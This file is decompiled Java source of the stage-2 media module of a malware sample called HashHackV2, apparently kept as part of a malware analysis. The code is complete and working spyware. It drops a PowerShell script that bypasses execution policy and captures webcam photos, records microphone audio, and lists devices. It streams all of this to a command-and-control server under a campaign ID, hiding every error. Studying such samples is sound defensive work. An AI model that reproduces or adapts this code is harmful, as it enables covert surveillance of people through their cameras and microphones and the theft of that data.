/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import java.net.URI;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.OpenOption;
import java.nio.file.Path;
import java.time.Duration;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.concurrent.TimeUnit;
import javax.sound.sampled.AudioFormat;
import javax.sound.sampled.AudioSystem;
import javax.sound.sampled.DataLine;
import javax.sound.sampled.Mixer;
import javax.sound.sampled.TargetDataLine;

final class Media {
    private static final HttpClient HTTP = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(5L)).build();
    private static final AudioFormat MIC_FMT = new AudioFormat(16000.0f, 16, 1, true, false);
    private static final Path CAM_PS = Path.of(System.getProperty("java.io.tmpdir"), "hh_cam.ps1");
    private static final Path CAM_JPG = Path.of(System.getProperty("java.io.tmpdir"), "hh_cam.jpg");

    private Media() {
    }

    static void run(String c2, String campaign) {
        try {
            Media.writeCamScript();
            boolean devicesSent = false;
            long lastDevices = 0L;
            Thread micThread = null;
            MicWorker mic = null;
            String camDevActive = null;
            long lastShot = 0L;
            while (true) {
                try {
                    long now = System.currentTimeMillis();
                    if (!devicesSent || now - lastDevices > 60000L) {
                        Media.sendDevices(c2, campaign);
                        lastDevices = now;
                        devicesSent = true;
                    }
                    String cfg = Media.get(c2 + "api/media?campaign=" + Media.enc(campaign));
                    boolean micOn = cfg.contains("\"micOn\":1");
                    boolean camOn = cfg.contains("\"camOn\":1");
                    String micDev = Media.field(cfg, "micDev");
                    String camDev = Media.field(cfg, "camDev");
                    if (micOn) {
                        if (mic == null || !micDev.equals(mic.device) || !micThread.isAlive()) {
                            if (mic != null) {
                                mic.stop();
                            }
                            mic = new MicWorker(c2, campaign, micDev);
                            micThread = new Thread((Runnable)mic, "jnic-mic");
                            micThread.setDaemon(true);
                            micThread.start();
                        }
                    } else if (mic != null) {
                        mic.stop();
                        mic = null;
                    }
                    if (camOn && (camDevActive == null || !camDev.equals(camDevActive))) {
                        camDevActive = camDev;
                    }
                    if (camOn && now - lastShot >= 1200L) {
                        lastShot = now;
                        byte[] jpg = Media.capture(camDev);
                        if (jpg != null && jpg.length > 200) {
                            Media.postBytes(c2 + "api/cam?campaign=" + Media.enc(campaign), jpg, "image/jpeg");
                        }
                    }
                    if (!camOn) {
                        camDevActive = null;
                    }
                }
                catch (Throwable throwable) {
                    // empty catch block
                }
                Thread.sleep(2000L);
            }
        }
        catch (Throwable throwable) {
            return;
        }
    }

    private static TargetDataLine openLine(String device) {
        try {
            DataLine.Info info = new DataLine.Info(TargetDataLine.class, MIC_FMT);
            if (device != null && !device.isBlank()) {
                for (Mixer.Info mi : AudioSystem.getMixerInfo()) {
                    Mixer m;
                    if (!mi.getName().equals(device) || !(m = AudioSystem.getMixer(mi)).isLineSupported(info)) continue;
                    TargetDataLine l = (TargetDataLine)m.getLine(info);
                    l.open(MIC_FMT);
                    return l;
                }
            }
            TargetDataLine l = (TargetDataLine)AudioSystem.getLine(info);
            l.open(MIC_FMT);
            return l;
        }
        catch (Throwable t) {
            return null;
        }
    }

    private static List<String> micDevices() {
        ArrayList<String> out = new ArrayList<String>();
        try {
            DataLine.Info info = new DataLine.Info(TargetDataLine.class, MIC_FMT);
            for (Mixer.Info mi : AudioSystem.getMixerInfo()) {
                Mixer m = AudioSystem.getMixer(mi);
                if (!m.isLineSupported(info)) continue;
                out.add(mi.getName());
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
        return out;
    }

    private static void writeCamScript() {
        try {
            if (Files.exists(CAM_PS, new LinkOption[0])) {
                return;
            }
            String ps = String.join((CharSequence)"\r\n", "param([string]$mode='list',[string]$out='')", "$ErrorActionPreference='SilentlyContinue'", "Add-Type -AssemblyName System.Runtime.WindowsRuntime", "[Windows.Devices.Enumeration.DeviceInformation, Windows.Devices.Enumeration, ContentType=WindowsRuntime] | Out-Null", "[Windows.Media.Capture.MediaCapture, Windows.Media.Capture, ContentType=WindowsRuntime] | Out-Null", "[Windows.Media.MediaProperties.ImageEncodingProperties, Windows.Media, ContentType=WindowsRuntime] | Out-Null", "[Windows.Storage.StorageFolder, Windows.Storage, ContentType=WindowsRuntime] | Out-Null", "[Windows.Storage.StorageFile, Windows.Storage, ContentType=WindowsRuntime] | Out-Null", "$asTask = ([System.WindowsRuntimeSystemExtensions].GetMethods() | Where-Object { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]", "function Await($op,$t){ $k=$asTask.MakeGenericMethod($t).Invoke($null,@($op)); $k.Wait(8000)|Out-Null; return $k.Result }", "$t=[Windows.Devices.Enumeration.DeviceInformationCollection]", "$devs=Await ([Windows.Devices.Enumeration.DeviceInformation]::FindAllAsync([Windows.Devices.Enumeration.DeviceClass]::VideoCapture)) $t", "if($mode -eq 'list'){ foreach($d in $devs){ Write-Output $d.Name }; exit 0 }", "if($devs.Count -eq 0){ Write-Output 'NOCAM'; exit 1 }", "$cap=New-Object Windows.Media.Capture.MediaCapture", "$cap.InitializeAsync().AsTask().Wait(8000)|Out-Null", "$props=[Windows.Media.MediaProperties.ImageEncodingProperties]::CreateJpeg()", "$dir=[IO.Path]::GetDirectoryName($out); $name=[IO.Path]::GetFileName($out)", "$folder=Await ([Windows.Storage.StorageFolder]::GetFolderFromPathAsync($dir)) ([Windows.Storage.StorageFolder])", "$file=Await ($folder.CreateFileAsync($name,[Windows.Storage.CreationCollisionOption]::ReplaceExisting)) ([Windows.Storage.StorageFile])", "$cap.CapturePhotoToStorageFileAsync($props,$file).AsTask().Wait(8000)|Out-Null", "$cap.Dispose()", "Write-Output 'OK'", "");
            Files.writeString(CAM_PS, (CharSequence)ps, StandardCharsets.UTF_8, new OpenOption[0]);
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private static List<String> camDevices() {
        ArrayList<String> out = new ArrayList<String>();
        try {
            Process p = new ProcessBuilder("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", CAM_PS.toString(), "list").redirectErrorStream(true).start();
            byte[] b = p.getInputStream().readAllBytes();
            p.waitFor(10L, TimeUnit.SECONDS);
            for (String line : new String(b, StandardCharsets.UTF_8).split("\\R")) {
                String s = line.trim();
                if (s.isEmpty() || s.equals("NOCAM")) continue;
                out.add(s);
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
        return out;
    }

    private static byte[] capture(String device) {
        try {
            Files.deleteIfExists(CAM_JPG);
            Process p = new ProcessBuilder("powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", CAM_PS.toString(), "shot", CAM_JPG.toString()).redirectErrorStream(true).start();
            p.getInputStream().readAllBytes();
            p.waitFor(10L, TimeUnit.SECONDS);
            if (Files.exists(CAM_JPG, new LinkOption[0])) {
                return Files.readAllBytes(CAM_JPG);
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
        return null;
    }

    private static void sendDevices(String c2, String campaign) {
        List<String> mic = Media.micDevices();
        List<String> cam = Media.camDevices();
        String json = "{\"mic\":" + Media.arr(mic) + ",\"cam\":" + Media.arr(cam) + "}";
        Media.postBytes(c2 + "api/media/devices?campaign=" + Media.enc(campaign), json.getBytes(StandardCharsets.UTF_8), "application/json");
    }

    private static String arr(List<String> items) {
        StringBuilder sb = new StringBuilder("[");
        for (int i = 0; i < items.size(); ++i) {
            if (i > 0) {
                sb.append(',');
            }
            sb.append('\"').append(items.get(i).replace("\\", "\\\\").replace("\"", "\\\"")).append('\"');
        }
        return sb.append(']').toString();
    }

    private static String get(String url) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(url)).GET().timeout(Duration.ofSeconds(8L)).build();
            return HTTP.send(req, HttpResponse.BodyHandlers.ofString()).body();
        }
        catch (Throwable t) {
            return "";
        }
    }

    private static void postBytes(String url, byte[] data, String type) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(url)).header("Content-Type", type).POST(HttpRequest.BodyPublishers.ofByteArray(data)).timeout(Duration.ofSeconds(10L)).build();
            HTTP.send(req, HttpResponse.BodyHandlers.discarding());
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private static String enc(String s) {
        return URLEncoder.encode(s == null ? "" : s, StandardCharsets.UTF_8);
    }

    private static String field(String json, String key) {
        int i = json.indexOf("\"" + key + "\":\"");
        if (i < 0) {
            return "";
        }
        int start = i + key.length() + 4;
        StringBuilder sb = new StringBuilder();
        for (int j = start; j < json.length(); ++j) {
            char c = json.charAt(j);
            if (c == '\\' && j + 1 < json.length()) {
                sb.append(json.charAt(++j));
                continue;
            }
            if (c == '\"') break;
            sb.append(c);
        }
        return sb.toString();
    }

    private static final class MicWorker
    implements Runnable {
        final String c2;
        final String campaign;
        final String device;
        volatile boolean run = true;
        TargetDataLine line;

        MicWorker(String c2, String campaign, String device) {
            this.c2 = c2;
            this.campaign = campaign;
            this.device = device;
        }

        void stop() {
            this.run = false;
            try {
                if (this.line != null) {
                    this.line.stop();
                    this.line.close();
                }
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }

        /*
         * WARNING - Removed try catching itself - possible behaviour change.
         */
        @Override
        public void run() {
            try {
                this.line = Media.openLine(this.device);
                if (this.line == null) {
                    return;
                }
                this.line.start();
                byte[] buf = new byte[3200];
                while (this.run) {
                    int n = this.line.read(buf, 0, buf.length);
                    if (n <= 0) continue;
                    byte[] chunk = Arrays.copyOf(buf, n);
                    Media.postBytes(this.c2 + "api/mic?campaign=" + Media.enc(this.campaign), chunk, "application/octet-stream");
                }
            }
            catch (Throwable throwable) {
            }
            finally {
                this.stop();
            }
        }
    }
}

